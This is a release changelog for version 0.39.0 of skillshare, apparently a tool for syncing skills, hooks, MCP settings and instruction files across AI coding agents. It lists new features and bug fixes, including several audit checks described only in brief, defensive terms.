# Changelog

## [0.39.0](https://github.com/runkids/skillshare/compare/v0.38.10...v0.39.0) (2027-01-01)


### New Features

* **audit:** scan hidden folders and every text file in a skill ([#2298](https://github.com/runkids/skillshare/issues/2298)) ([4e34de0](https://github.com/runkids/skillshare/commit/4e34de04df8844e5d13a359f842f6e2be1639353))
* **hooks:** one window for editing, Pi Roam hooks, and Format for code ([#2354](https://github.com/runkids/skillshare/issues/2354)) ([3eee204](https://github.com/runkids/skillshare/commit/3eee204ca6d56ea2f8a12b881918422709affee8))
* **hooks:** show every hook on a canvas and block the ones you do not want ([#2346](https://github.com/runkids/skillshare/issues/2346)) ([cbda425](https://github.com/runkids/skillshare/commit/cbda425f88800b29e598c38857f13ebfb70a3aea))
* **i18n:** add Vietnamese translation (README, dashboard UI, website docs) ([#2223](https://github.com/runkids/skillshare/issues/2223)) ([0c2edbb](https://github.com/runkids/skillshare/commit/0c2edbbc7289f2fd70befdbdc24457e838323b50))
* **install:** share a project's agents through config.yaml ([#2289](https://github.com/runkids/skillshare/issues/2289)) ([eb17d08](https://github.com/runkids/skillshare/commit/eb17d08d5ae352f817f748def86b4d197586ff22))
* **install:** use a CLI's own skill installer as a skill source ([#2340](https://github.com/runkids/skillshare/issues/2340)) ([65ed595](https://github.com/runkids/skillshare/commit/65ed595f1dee6f4e9bb27261bd22bad2a15377fe)), refs [#1500](https://github.com/runkids/skillshare/issues/1500)
* **mcp:** add group filter, pagination, total count, and user-first ranking to list_skills ([#2129](https://github.com/runkids/skillshare/issues/2129)) ([3681fa3](https://github.com/runkids/skillshare/commit/3681fa3cbe77f76482a3af3fc44255bab63ee182))
* **memory:** review, archive and recall shared Markdown notes ([#2343](https://github.com/runkids/skillshare/issues/2343)) ([b4fb40a](https://github.com/runkids/skillshare/commit/b4fb40afe1c26628f204374f88f45a2f4153d311))
* **plugin:** support named OMP profiles ([#2133](https://github.com/runkids/skillshare/issues/2133)) ([041fd01](https://github.com/runkids/skillshare/commit/041fd01c1898fc5f139bd31158a2dfc7bc7b920e)), refs [#2000](https://github.com/runkids/skillshare/issues/2000)
* **project:** add and remove single filter patterns with project edit ([#2307](https://github.com/runkids/skillshare/issues/2307)) ([005b7e0](https://github.com/runkids/skillshare/commit/005b7e0c2de0f46650e84ae1d6818120961cd0e1)), refs [#2199](https://github.com/runkids/skillshare/issues/2199)
* **run:** start a target's Agent with `skillshare run` ([#2390](https://github.com/runkids/skillshare/issues/2390)) ([fd59f4a](https://github.com/runkids/skillshare/commit/fd59f4ae114a296861416582a09530a23a554ca8))
* **run:** start Agents on Windows ([#2398](https://github.com/runkids/skillshare/issues/2398)) ([bb3a2aa](https://github.com/runkids/skillshare/commit/bb3a2aab7c0636e841945256e005e71d677980d9))
* **server:** list a repo's skills without downloading all of it ([#2362](https://github.com/runkids/skillshare/issues/2362)) ([1a0346c](https://github.com/runkids/skillshare/commit/1a0346c2800046b7241d35927f6968608831387a))
* support Pi Roam in targets, projects and Add plugin ([#2342](https://github.com/runkids/skillshare/issues/2342)) ([a1876a5](https://github.com/runkids/skillshare/commit/a1876a5188645de5766c64e82e871eda4cdac3dd))
* **targets:** support the Freebuff CLI and Codebuff alias ([#2333](https://github.com/runkids/skillshare/issues/2333)) ([16244de](https://github.com/runkids/skillshare/commit/16244dee35575a369fa2776a713b3704b6d4ffa3)), refs [#1992](https://github.com/runkids/skillshare/issues/1992)
* **ui:** animate sections that open and close across the dashboard ([#2192](https://github.com/runkids/skillshare/issues/2192)) ([57b1776](https://github.com/runkids/skillshare/commit/57b17765e225c2a43a312512f36177a34ca21858))
* **ui:** explain features with short animations and a feature guide ([#2300](https://github.com/runkids/skillshare/issues/2300)) ([1667526](https://github.com/runkids/skillshare/commit/16675260f29cc166666b8e12561ebb9a13b7e75c))
* **ui:** hooks timeline, a fuller relation map and one sync state across the dashboard ([#2244](https://github.com/runkids/skillshare/issues/2244)) ([5ba3d19](https://github.com/runkids/skillshare/commit/5ba3d195fcfdf20a486b0dd1e60344bacf6ed45a))
* **ui:** introduce what skillshare does first in the feature guide ([d11f5f3](https://github.com/runkids/skillshare/commit/d11f5f368e651f0644a6553a08a144ab3ae1391d))
* **ui:** keep the hooks board readable with many hooks ([#2357](https://github.com/runkids/skillshare/issues/2357)) ([d54908c](https://github.com/runkids/skillshare/commit/d54908c0e87aacf081fc1b8bf47c5f2e54a22d49))
* **ui:** make the memory tools easy to find and use ([#2202](https://github.com/runkids/skillshare/issues/2202)) ([073445f](https://github.com/runkids/skillshare/commit/073445f9fc3777e12ef3a6a1d0d3f1a944c40a96))
* **ui:** put notes and shared files first, and choose who reads them in one list ([#2391](https://github.com/runkids/skillshare/issues/2391)) ([952a75d](https://github.com/runkids/skillshare/commit/952a75d864e5cc3445bffb307488c58ecbcc623e))
* **ui:** show and edit relations on a dashboard map ([#2221](https://github.com/runkids/skillshare/issues/2221)) ([618563d](https://github.com/runkids/skillshare/commit/618563d9859ae9063951f7bd764df22a6a37fd16))
* **ui:** show how extras, MCP servers and instruction files connect ([#2193](https://github.com/runkids/skillshare/issues/2193)) ([7abd086](https://github.com/runkids/skillshare/commit/7abd086d471ffa93cc730bdd941d1fe8aa75674d))
* **ui:** show the typed repo in the install animation and say when a download is slow ([#2361](https://github.com/runkids/skillshare/issues/2361)) ([69b8cd8](https://github.com/runkids/skillshare/commit/69b8cd8d8b401385e53ed8267fb39d0aed95b448))
* **ui:** switch skills per project from the Skills page ([#2324](https://github.com/runkids/skillshare/issues/2324)) ([9d49662](https://github.com/runkids/skillshare/commit/9d496622e6ba68a80703c451bad0ec97c1fc312a)), refs [#2199](https://github.com/runkids/skillshare/issues/2199)


### Bug Fixes

* **agents:** match converted agents by the filename sync writes ([#1745](https://github.com/runkids/skillshare/issues/1745)) ([58eb5a3](https://github.com/runkids/skillshare/commit/58eb5a37215d99a782d3831ffb01614b480ba279)), refs [#1479](https://github.com/runkids/skillshare/issues/1479)
* **agents:** restore recorded agents with a global install ([#2284](https://github.com/runkids/skillshare/issues/2284)) ([bb51d2a](https://github.com/runkids/skillshare/commit/bb51d2a9b234bcebdbc66f6a5deb562a8e96b15c))
* **analyze:** apply --filter the same way in JSON and --fail-on ([#1707](https://github.com/runkids/skillshare/issues/1707)) ([6337cb8](https://github.com/runkids/skillshare/commit/6337cb8bf6ea4699493e2c4fa2c1cf32d64b6f68))
* **analyze:** count dependency skills exposed by whole-folder links ([#2338](https://github.com/runkids/skillshare/issues/2338)) ([ddaa1f2](https://github.com/runkids/skillshare/commit/ddaa1f21b8a470d1457115938564c319bfbebe57))
* **analyze:** count prefixed skill names in context estimates ([#1742](https://github.com/runkids/skillshare/issues/1742)) ([b445797](https://github.com/runkids/skillshare/commit/b4457970d242556f4e5d6e4b427a64d3ae77fda9))
* **analyze:** count skills shared under standard naming ([#1681](https://github.com/runkids/skillshare/issues/1681)) ([620e188](https://github.com/runkids/skillshare/commit/620e188c5294a3e634a5e9ce3df66f95fd9bca23)), refs [#1482](https://github.com/runkids/skillshare/issues/1482)
* **analyze:** don't count blocked or rejected source skills ([#1704](https://github.com/runkids/skillshare/issues/1704)) ([7c4d2b7](https://github.com/runkids/skillshare/commit/7c4d2b77edf059b2dd384f1fea17c5218df301ef)), refs [#1482](https://github.com/runkids/skillshare/issues/1482)
* **analyze:** recognize multilingual and extended English trigger phrases ([#1521](https://github.com/runkids/skillshare/issues/1521)) ([fcd592a](https://github.com/runkids/skillshare/commit/fcd592a77e61cd9eb355ccbe248cd246eb369f49))
* **analyze:** report a configured target that has no skills ([#1650](https://github.com/runkids/skillshare/issues/1650)) ([c2f844a](https://github.com/runkids/skillshare/commit/c2f844a7b02564807959a7474dad1cf41d38c522)), refs [#1481](https://github.com/runkids/skillshare/issues/1481)
* **analyze:** say the 5000-token body limit is a spec recommendation ([f8eb8e6](https://github.com/runkids/skillshare/commit/f8eb8e6e6f4621fef456124a325bb00e555cbbcf))
* **analyze:** show targets with different skills separately ([#1694](https://github.com/runkids/skillshare/issues/1694)) ([4083ea0](https://github.com/runkids/skillshare/commit/4083ea0937782cb968cdaf6136b93d5c3729a30f)), refs [#1481](https://github.com/runkids/skillshare/issues/1481)
* **audit:** block code that is decompressed and then run ([#2293](https://github.com/runkids/skillshare/issues/2293)) ([7e209d0](https://github.com/runkids/skillshare/commit/7e209d0e3db3c6f686e8f529ee9c712c523de7d8))
* **audit:** block skills that have a script run on installation ([#2323](https://github.com/runkids/skillshare/issues/2323)) ([b8a5edc](https://github.com/runkids/skillshare/commit/b8a5edcbd8b463af92f29d4b0ef84870430efb8d))
* **audit:** detect text hidden in Unicode variation selectors ([#2278](https://github.com/runkids/skillshare/issues/2278)) ([dffa3af](https://github.com/runkids/skillshare/commit/dffa3af5c25382596ea89ffc60af3d2bb3a67a09))
* **audit:** honor audit.profile and global block_threshold fallback in install, update, and project mode ([#2255](https://github.com/runkids/skillshare/issues/2255)) ([1876d9c](https://github.com/runkids/skillshare/commit/1876d9c59d7af3b85c34f14395ead4a5df9a4ae4))
* **audit:** list the metadata analyzer in audit --help ([#2210](https://github.com/runkids/skillshare/issues/2210)) ([029b396](https://github.com/runkids/skillshare/commit/029b396dae7bffd948ce726cb93249261a966e88)), refs [#1779](https://github.com/runkids/skillshare/issues/1779)
* **audit:** make --profile strict block on HIGH after init ([#2290](https://github.com/runkids/skillshare/issues/2290)) ([c332ed9](https://github.com/runkids/skillshare/commit/c332ed906cde0d5cb8499f32343d9cf93d4a532e))
* **audit:** redact hook file findings at any depth ([#2309](https://github.com/runkids/skillshare/issues/2309)) ([8814af0](https://github.com/runkids/skillshare/commit/8814af042dfb7e02a631fbf925f6e802e1219ba1))
* **audit:** use the install threshold for unpacked plugins and MCP edits ([#2308](https://github.com/runkids/skillshare/issues/2308)) ([f21f631](https://github.com/runkids/skillshare/commit/f21f631471b694fbb4ed7dc1bb03acdf1483bf5e))
* **backup:** keep same-second restores current and sync batches together ([#2231](https://github.com/runkids/skillshare/issues/2231)) ([4fef20d](https://github.com/runkids/skillshare/commit/4fef20dd0768108a1884c0484330714f4f009969)), refs [#1436](https://github.com/runkids/skillshare/issues/1436)
* **backup:** never restore another kind or folder's backup without asking ([#2216](https://github.com/runkids/skillshare/issues/2216)) ([a8869ab](https://github.com/runkids/skillshare/commit/a8869ab0596236c46c1ac06933449bd4a4a60da2))
* **backup:** reject restores to a different resource kind or directory ([#2215](https://github.com/runkids/skillshare/issues/2215)) ([d9f01ca](https://github.com/runkids/skillshare/commit/d9f01ca607e211f9a2f665f850f2fdb19e29a85e)), refs [#1451](https://github.com/runkids/skillshare/issues/1451)
* **check:** count repos with uncommitted changes in the summary ([#2279](https://github.com/runkids/skillshare/issues/2279)) ([b6b187b](https://github.com/runkids/skillshare/commit/b6b187bb68a4adafc80f0630b7b995b55d03bbff))
* **check:** mark remote skill stale when its folder loses SKILL.md ([#2153](https://github.com/runkids/skillshare/issues/2153)) ([5c5b7f9](https://github.com/runkids/skillshare/commit/5c5b7f949e87acc429968e11d7d5d9a6c19af832)), refs [#2004](https://github.com/runkids/skillshare/issues/2004)
* **check:** say '1 agent needs attention' for singular agent ([#2131](https://github.com/runkids/skillshare/issues/2131)) ([dff35a2](https://github.com/runkids/skillshare/commit/dff35a2a11ed0841322449faef2a07509c3cdd6e))
* **cli:** combine repeated install and init filters and report missed exclusions ([#2185](https://github.com/runkids/skillshare/issues/2185)) ([7ded6f9](https://github.com/runkids/skillshare/commit/7ded6f967acd48021127c6b4c3690056a89add14))
* **cli:** keep explicit scope in update and check suggestions ([#2226](https://github.com/runkids/skillshare/issues/2226)) ([5024a7c](https://github.com/runkids/skillshare/commit/5024a7c141805fc09a9bbdffc84c1328bb8a1395)), refs [#2225](https://github.com/runkids/skillshare/issues/2225)
* **cli:** keep the selected scope in diff and uninstall hints ([#2222](https://github.com/runkids/skillshare/issues/2222)) ([f644291](https://github.com/runkids/skillshare/commit/f644291763dade30223ea2cffc731806218cdf2f)), refs [#2201](https://github.com/runkids/skillshare/issues/2201)
* **cli:** resolve documented target aliases before lookup and registration ([#2331](https://github.com/runkids/skillshare/issues/2331)) ([bc9527a](https://github.com/runkids/skillshare/commit/bc9527a06730b8bff06447ae3d009fff704308b8)), refs [#1961](https://github.com/runkids/skillshare/issues/1961)
* **collect:** take a shared name from one target and say which ([#1655](https://github.com/runkids/skillshare/issues/1655)) ([88de8de](https://github.com/runkids/skillshare/commit/88de8dec46005a111ef5b5d6a19c8ff0036a3cf4))
* **config:** follow yaml.v3 inline rules in the unknown key check ([9e1b70c](https://github.com/runkids/skillshare/commit/9e1b70c1e751e8a9ef2c3bf928fefe8bcddaa2a6))
* **config:** follow yaml.v3 inline rules in the unknown key check ([e28cfd4](https://github.com/runkids/skillshare/commit/e28cfd47256dcea539f348dec1bc35ba96aa91c7))
* copy a git link when checkout writes it as text ([#2326](https://github.com/runkids/skillshare/issues/2326)) ([a517f1a](https://github.com/runkids/skillshare/commit/a517f1a9d5f77124e0eb30bf5629db4da4738fe6))
* **diff:** preview prefixed skill names as sync writes them ([#1740](https://github.com/runkids/skillshare/issues/1740)) ([0827940](https://github.com/runkids/skillshare/commit/0827940288936b6f806bf7882ad5e5c818a42976)), refs [#1480](https://github.com/runkids/skillshare/issues/1480)
* **diff:** report a sync manifest that cannot be read instead of crashing ([95150a1](https://github.com/runkids/skillshare/commit/95150a1956c7fa612e038a7196cb0ccb1e71ec74))
* **diff:** report stale copies of folder extras ([#1579](https://github.com/runkids/skillshare/issues/1579)) ([04a86c7](https://github.com/runkids/skillshare/commit/04a86c7dc0b26d1008b812d4141589d752760a7a)), refs [#1434](https://github.com/runkids/skillshare/issues/1434)
* **diff:** resolve a project's extras targets as sync does ([#2383](https://github.com/runkids/skillshare/issues/2383)) ([dbbb6b5](https://github.com/runkids/skillshare/commit/dbbb6b55e2dc41d495e3b3a9743bd32fa60b0f9b))
* **diff:** show file stat and patch output for agents ([#2321](https://github.com/runkids/skillshare/issues/2321)) ([79a55f6](https://github.com/runkids/skillshare/commit/79a55f673ab7ac5779461a86edcec138e30ec183))
* **diff:** suggest a sync of extras only where it helps ([#2385](https://github.com/runkids/skillshare/issues/2385)) ([d09d43b](https://github.com/runkids/skillshare/commit/d09d43b5a8a25e0e407b64adf415362fcb35febe))
* **discovery:** skip node_modules inside skills ([#2276](https://github.com/runkids/skillshare/issues/2276)) ([439c79d](https://github.com/runkids/skillshare/commit/439c79d32ab8a8081cba95d716680cecfb91e5c4))
* **doctor:** exit 1 in text mode when it finds errors ([#2282](https://github.com/runkids/skillshare/issues/2282)) ([e202f39](https://github.com/runkids/skillshare/commit/e202f3976b1f9bc35bdda19b1017a12e2a8e91cd))
* **doctor:** report a missing extra source as an error in the extras check ([#2274](https://github.com/runkids/skillshare/issues/2274)) ([e4e24e7](https://github.com/runkids/skillshare/commit/e4e24e7c01ed39216a3bf26282b14cb7c97845c9))
* **doctor:** report sync drift when every skill is missing from a target ([#2350](https://github.com/runkids/skillshare/issues/2350)) ([cbd2a94](https://github.com/runkids/skillshare/commit/cbd2a948f3af350486d977fe81f4891716b60ab0)), refs [#1912](https://github.com/runkids/skillshare/issues/1912)
* **doctor:** report unfollowed linked folders in agents source ([#2151](https://github.com/runkids/skillshare/issues/2151)) ([b14168b](https://github.com/runkids/skillshare/commit/b14168ba32cca9880883e9d12354d66f2a1eb2c4)), refs [#2036](https://github.com/runkids/skillshare/issues/2036)
* **doctor:** test link support in a folder of its own ([#2310](https://github.com/runkids/skillshare/issues/2310)) ([9738930](https://github.com/runkids/skillshare/commit/9738930f7c71c4c84af35f970fec52a40f9621c0))
* **doctor:** warn on shadowed legacy source settings and update docs ([#2311](https://github.com/runkids/skillshare/issues/2311)) ([fe28a98](https://github.com/runkids/skillshare/commit/fe28a9819e7f9a7b41902c3553d6464e00e723ab))
* **doctor:** warn when Hermes will not load a project's synced skills ([#2344](https://github.com/runkids/skillshare/issues/2344)) ([af09db3](https://github.com/runkids/skillshare/commit/af09db3efc23e756a7edd4e80ee1abd658407e8f))
* don't offer the Gemini CLI when only Antigravity is installed ([#2374](https://github.com/runkids/skillshare/issues/2374)) ([edc5633](https://github.com/runkids/skillshare/commit/edc56333c080875b134c56f1cb67382fa10dc9af))
* **extensions:** drop Claude color names in opencode-agents converter ([#2370](https://github.com/runkids/skillshare/issues/2370)) ([067660d](https://github.com/runkids/skillshare/commit/067660d63322ba7c122187d2d8593224baacb1aa))
* **extensions:** keep backslashes and block descriptions in TOML output ([#2301](https://github.com/runkids/skillshare/issues/2301)) ([cc99216](https://github.com/runkids/skillshare/commit/cc99216612d497bb142cb8ec014e065c393da418)), refs [#1903](https://github.com/runkids/skillshare/issues/1903)
* **extensions:** keep dollar amounts in gemini-commands output ([#2335](https://github.com/runkids/skillshare/issues/2335)) ([31414aa](https://github.com/runkids/skillshare/commit/31414aa17511645c349f59dc4114ab8b98fbe825)), refs [#1596](https://github.com/runkids/skillshare/issues/1596)
* **extras:** clean up managed blocks and imports from earlier modes on remove ([#2254](https://github.com/runkids/skillshare/issues/2254)) ([2da4f21](https://github.com/runkids/skillshare/commit/2da4f21b25870fed78f598b07984859cfc3db113))
* **extras:** deliver files on the first sync after a file becomes a folder ([#1697](https://github.com/runkids/skillshare/issues/1697)) ([191c4c0](https://github.com/runkids/skillshare/commit/191c4c0b403e1768518f3242947acfcd0cb9b600))
* **extras:** escape spaces in the managed import line ([#2303](https://github.com/runkids/skillshare/issues/2303)) ([a61e97a](https://github.com/runkids/skillshare/commit/a61e97ab56c36aebef92dd3e75ad06a033a609ef))
* **extras:** fail when a file could not be collected ([#2073](https://github.com/runkids/skillshare/issues/2073)) ([da5927d](https://github.com/runkids/skillshare/commit/da5927dc26fd2fbc2d2e9da3aaeb6eb9c8b1d9ed))
* **extras:** keep the copies of other extras in a shared folder ([#2392](https://github.com/runkids/skillshare/issues/2392)) ([e722c6a](https://github.com/runkids/skillshare/commit/e722c6aab0e14801a9f7e6f2147f1ebaa9e1d2d9))
* **extras:** keep the first file when converted names collide ([#1683](https://github.com/runkids/skillshare/issues/1683)) ([cdb1d9c](https://github.com/runkids/skillshare/commit/cdb1d9cdae5548cead004f62287a94d40871e899))
* **extras:** make previews and renames match what sync does ([#2395](https://github.com/runkids/skillshare/issues/2395)) ([22c062c](https://github.com/runkids/skillshare/commit/22c062cfa5f0535ec22b12ab1e658f9110a6cacd))
* **extras:** preserve edited blocks and shared file contents across mode changes ([#2187](https://github.com/runkids/skillshare/issues/2187)) ([c09894a](https://github.com/runkids/skillshare/commit/c09894a659c7fc7071cc4acff17e1aa25e772fd8))
* **extras:** preserve targets when a project rename hides the restore point ([#2252](https://github.com/runkids/skillshare/issues/2252)) ([fd03796](https://github.com/runkids/skillshare/commit/fd03796564df4374419f2d4931aed618f11d7763)), refs [#2240](https://github.com/runkids/skillshare/issues/2240)
* **extras:** prevent writes into another extra’s source directory ([#2251](https://github.com/runkids/skillshare/issues/2251)) ([acaa5f8](https://github.com/runkids/skillshare/commit/acaa5f8f3e5f259f834d4be862e7c72582abfede)), refs [#2242](https://github.com/runkids/skillshare/issues/2242)
* **extras:** print the resolved source folder in extras init ([#2286](https://github.com/runkids/skillshare/issues/2286)) ([d5d40aa](https://github.com/runkids/skillshare/commit/d5d40aac63b834d9d00df69336e2fa2c80268a4a))
* **extras:** reject relative sources in global extras ([#2262](https://github.com/runkids/skillshare/issues/2262)) ([e8bd53a](https://github.com/runkids/skillshare/commit/e8bd53af726fea702f4721fbae9cd3b870a5a44b)), refs [#1799](https://github.com/runkids/skillshare/issues/1799)
* **extras:** report copies left after a project moved ([#2399](https://github.com/runkids/skillshare/issues/2399)) ([49d2e8c](https://github.com/runkids/skillshare/commit/49d2e8c86709bf80ed02aa3bfeeaae9b2d6ba803))
* **extras:** return flattened files to their source path on collect ([#1589](https://github.com/runkids/skillshare/issues/1589)) ([350644b](https://github.com/runkids/skillshare/commit/350644b5f7e791af6ae6c36a571fc0625aa8b3de))
* **extras:** show what sync will remove before it removes it ([#2387](https://github.com/runkids/skillshare/issues/2387)) ([5fb5c5a](https://github.com/runkids/skillshare/commit/5fb5c5a6cbad8e225a7eceeb943d774a273221d6))
* **git:** keep Python caches out of source commits ([#2239](https://github.com/runkids/skillshare/issues/2239)) ([7baf7db](https://github.com/runkids/skillshare/commit/7baf7dbdb10825f303613b03e88ef0edc00f29da))
* **git:** keep Unicode filenames readable in commit and sync previews ([#2238](https://github.com/runkids/skillshare/issues/2238)) ([17262de](https://github.com/runkids/skillshare/commit/17262dea6612cf657a3fce9ca2c6c5a0aa62d337)), refs [#1684](https://github.com/runkids/skillshare/issues/1684)
* **git:** warn when ignored skill files stay local on commit and push ([#2232](https://github.com/runkids/skillshare/issues/2232)) ([69d30c7](https://github.com/runkids/skillshare/commit/69d30c757ca49177dbffcb96039bd6252aee4da4)), refs [#1669](https://github.com/runkids/skillshare/issues/1669)
* **hooks:** reject unknown names when importing native hooks ([#2248](https://github.com/runkids/skillshare/issues/2248)) ([4f90a43](https://github.com/runkids/skillshare/commit/4f90a43fead2591c90bd6b6f174a67d4b1ae3175)), refs [#2241](https://github.com/runkids/skillshare/issues/2241)
* **hooks:** warn about Git hooks left by a removed worktree ([#1643](https://github.com/runkids/skillshare/issues/1643)) ([14c0022](https://github.com/runkids/skillshare/commit/14c00223ab568b28e73a507bf20a3e7532503c9c))
* **i18n:** complete Vietnamese dashboard and relation map translations ([#2229](https://github.com/runkids/skillshare/issues/2229)) ([946e51c](https://github.com/runkids/skillshare/commit/946e51c8c4f118f0fdd283db8e55326c45f16d6d))
* **init:** detect Codex and Copilot projects by their own files ([#2394](https://github.com/runkids/skillshare/issues/2394)) ([8d7565c](https://github.com/runkids/skillshare/commit/8d7565c52cef8df4d5b8ffbaf169e4239fd79750))
* **init:** detect skills/ subdir when sibling folders have no SKILL.md ([#2320](https://github.com/runkids/skillshare/issues/2320)) ([c210be8](https://github.com/runkids/skillshare/commit/c210be8c1982b8fa63c48fb4fb6cb5701340f1fd))
* **init:** inspect fallback remote branch when default branch is unborn ([#2166](https://github.com/runkids/skillshare/issues/2166)) ([a676d99](https://github.com/runkids/skillshare/commit/a676d999126c1717571424c14f66162fab005674))
* **init:** move an identical nested skill aside after import ([#2348](https://github.com/runkids/skillshare/issues/2348)) ([59b542f](https://github.com/runkids/skillshare/commit/59b542f70f84098246213c1d1d3c2bfebd5d4853))
* **init:** preserve skill line endings across Git checkouts ([#2213](https://github.com/runkids/skillshare/issues/2213)) ([4903c2c](https://github.com/runkids/skillshare/commit/4903c2cfa88dc34f1589c9a7c881d1dceb6731b3))
* **init:** pull root repositories even when they have no skills ([#2233](https://github.com/runkids/skillshare/issues/2233)) ([8693221](https://github.com/runkids/skillshare/commit/8693221e7a6da5e05a37b112ba1cf5cac05ff5bb)), refs [#1701](https://github.com/runkids/skillshare/issues/1701)
* **init:** report existing skills in source instead of empty ([#2291](https://github.com/runkids/skillshare/issues/2291)) ([051b6fd](https://github.com/runkids/skillshare/commit/051b6fd0b91a38e61fc87e1845eb4834c985f095))
* **init:** say that config.yaml is not pulled when a repo is brought to a machine ([#2341](https://github.com/runkids/skillshare/issues/2341)) ([33dc6e1](https://github.com/runkids/skillshare/commit/33dc6e1b749c58039afbe46445b463f91a1145f4))
* **install:** accept the name of an existing source link in `--into` ([#1691](https://github.com/runkids/skillshare/issues/1691)) ([c62d73d](https://github.com/runkids/skillshare/commit/c62d73dfdef6de8e113ebcafbeb6b939b1eefdb1))
* **install:** accept tracked agent repos that install --track made ([#2405](https://github.com/runkids/skillshare/issues/2405)) ([c7e37b7](https://github.com/runkids/skillshare/commit/c7e37b76ee6ff81199832dcb62c7a34a9b68b9e9))
* **install:** create missing protected directories with sudo ([#2325](https://github.com/runkids/skillshare/issues/2325)) ([0e408e8](https://github.com/runkids/skillshare/commit/0e408e8f41cca06c3a26d1205169a96758f361ce))
* **install:** keep the login of a source URL out of shared files ([#2296](https://github.com/runkids/skillshare/issues/2296)) ([2f1d820](https://github.com/runkids/skillshare/commit/2f1d820f472c79818b02693bc157133696e22bb7))
* **install:** let teammates get skills a project cannot declare ([#2281](https://github.com/runkids/skillshare/issues/2281)) ([e41685f](https://github.com/runkids/skillshare/commit/e41685f1b5bf1ac92c85ab2975779f4f403462ca))
* **install:** preserve local edits when refreshing Git skills ([#2220](https://github.com/runkids/skillshare/issues/2220)) ([74eccf2](https://github.com/runkids/skillshare/commit/74eccf22d19b27ce58fffa4d133a89a45ee503b7))
* **install:** preview config groups without creating them and reject blocked agent paths ([#1728](https://github.com/runkids/skillshare/issues/1728)) ([5d82e81](https://github.com/runkids/skillshare/commit/5d82e812b7fc9672317ee6bb29ddabb55a4840eb))
* **install:** preview destination groups without creating them ([#2267](https://github.com/runkids/skillshare/issues/2267)) ([27ec170](https://github.com/runkids/skillshare/commit/27ec17067f059fb50897122bdcaf611bc12dee50)), refs [#1465](https://github.com/runkids/skillshare/issues/1465)
* **install:** rebuild a missing project skills list from the record ([#2347](https://github.com/runkids/skillshare/issues/2347)) ([2d82055](https://github.com/runkids/skillshare/commit/2d82055fba6ef9c8736155a84a70aef0439db298))
* **install:** refuse config installs inside another skill ([#1680](https://github.com/runkids/skillshare/issues/1680)) ([06c42dc](https://github.com/runkids/skillshare/commit/06c42dc9bd918264defaeb63e467ff958387ab26))
* **install:** restore Git data for tracked repos synced without it ([#1710](https://github.com/runkids/skillshare/issues/1710)) ([c71e6d9](https://github.com/runkids/skillshare/commit/c71e6d93f70a95b6e8f637b3112178d5d07db3d3))
* **install:** say when the Git token was not sent instead of "token rejected" ([#2381](https://github.com/runkids/skillshare/issues/2381)) ([574a268](https://github.com/runkids/skillshare/commit/574a2686e7fce38caf56c4ccb5583a7799644bd8))
* **install:** send the Git token to servers on a non-default port ([#2373](https://github.com/runkids/skillshare/issues/2373)) ([3842fb0](https://github.com/runkids/skillshare/commit/3842fb019b2df7cb7c3fdd62d067b0c530464af5)), refs [#1772](https://github.com/runkids/skillshare/issues/1772)
* **install:** stop when several skills share the name given to -s ([#2316](https://github.com/runkids/skillshare/issues/2316)) ([39812ff](https://github.com/runkids/skillshare/commit/39812ff2bef204644740fc7cbd9e5d61c4493032)), refs [#1575](https://github.com/runkids/skillshare/issues/1575)
* **instructions:** align project file detection with memory guidance ([a90176c](https://github.com/runkids/skillshare/commit/a90176c12fb75455addf145e95bd49c5f0f63ce2))
* **instructions:** give Goose a copy of shared instructions instead of a link ([#1733](https://github.com/runkids/skillshare/issues/1733)) ([a3bb7e4](https://github.com/runkids/skillshare/commit/a3bb7e4c39e0135de639c09b6c5991ca8385932a)), refs [#1539](https://github.com/runkids/skillshare/issues/1539)
* **instructions:** keep local edits when switching back to a managed block ([#2189](https://github.com/runkids/skillshare/issues/2189)) ([be85a79](https://github.com/runkids/skillshare/commit/be85a795515f144c493988ab25da4ede3d8086d2))
* **instructions:** keep project reach and memory guidance in sync ([632caac](https://github.com/runkids/skillshare/commit/632caac14df922daee67e7a88d58065a3c8b9b8e))
* **instructions:** match the project files tools really read ([6144a14](https://github.com/runkids/skillshare/commit/6144a144a8c2fdeefe2e035a4a7859e406416b41))
* **instructions:** protect linked readers when sharing global rules ([#2273](https://github.com/runkids/skillshare/issues/2273)) ([afe21fe](https://github.com/runkids/skillshare/commit/afe21fe42e80c5cd8008a3083afc859e73d07f6b))
* let an exact name win over a glob in uninstall, install and update ([#2285](https://github.com/runkids/skillshare/issues/2285)) ([d8a122c](https://github.com/runkids/skillshare/commit/d8a122c4716180c98480b3afda3b4fa22b18a4c6))
* **link:** create the skills folder when it is missing ([#1638](https://github.com/runkids/skillshare/issues/1638)) ([ceca7d7](https://github.com/runkids/skillshare/commit/ceca7d777ae117d7f7e6b0353198b99cdaa8956e))
* **link:** ignore project source links in managed .gitignore ([#2334](https://github.com/runkids/skillshare/issues/2334)) ([2bc71c3](https://github.com/runkids/skillshare/commit/2bc71c3a7a0ab1f8689aea2312043658c315bfc7))
* **list:** distinguish plain underscore folders from tracked repositories ([#1677](https://github.com/runkids/skillshare/issues/1677)) ([da388be](https://github.com/runkids/skillshare/commit/da388be63c3ae6f40ab5c31b6f96557ec88c9444))
* **list:** restore SKILL.md when m is pressed twice ([752699b](https://github.com/runkids/skillshare/commit/752699b0c41051501d2c93127d63907f9b0f7021))
* **list:** restore SKILL.md when m is pressed twice ([f76157e](https://github.com/runkids/skillshare/commit/f76157e9a1e30cc7fc4c27aa3a04aa88833b9a07))
* **list:** say when pressing m undoes the last press ([f9ca0aa](https://github.com/runkids/skillshare/commit/f9ca0aa7b0c0ed2bcbd30bfeae1fd2610d02778c))
* **log:** apply `log.max_entries` to every command and dashboard action ([#1667](https://github.com/runkids/skillshare/issues/1667)) ([c61feb8](https://github.com/runkids/skillshare/commit/c61feb8485827b44416632302ba39bb0f793cc4d)), refs [#1483](https://github.com/runkids/skillshare/issues/1483)
* **log:** read --since dates as local midnight ([#2353](https://github.com/runkids/skillshare/issues/2353)) ([3e828cf](https://github.com/runkids/skillshare/commit/3e828cf279f83fc4b193305fa963062f335f25ba))
* **mcp:** allow importing Gemini CLI entries using url with type http ([#2349](https://github.com/runkids/skillshare/issues/2349)) ([ab955de](https://github.com/runkids/skillshare/commit/ab955de9f2ed9ea2654a0da34f87f0886702865a))
* **mcp:** preserve JSONC comments around server entries ([#2176](https://github.com/runkids/skillshare/issues/2176)) ([f9ff8e1](https://github.com/runkids/skillshare/commit/f9ff8e126a36414b34f1723fc205f510779d0127)), refs [#1899](https://github.com/runkids/skillshare/issues/1899)
* **mcp:** report a ~/ server command in mcp check ([#2139](https://github.com/runkids/skillshare/issues/2139)) ([48a1244](https://github.com/runkids/skillshare/commit/48a124474ab0f637b0597df7e42584e0b995e604))
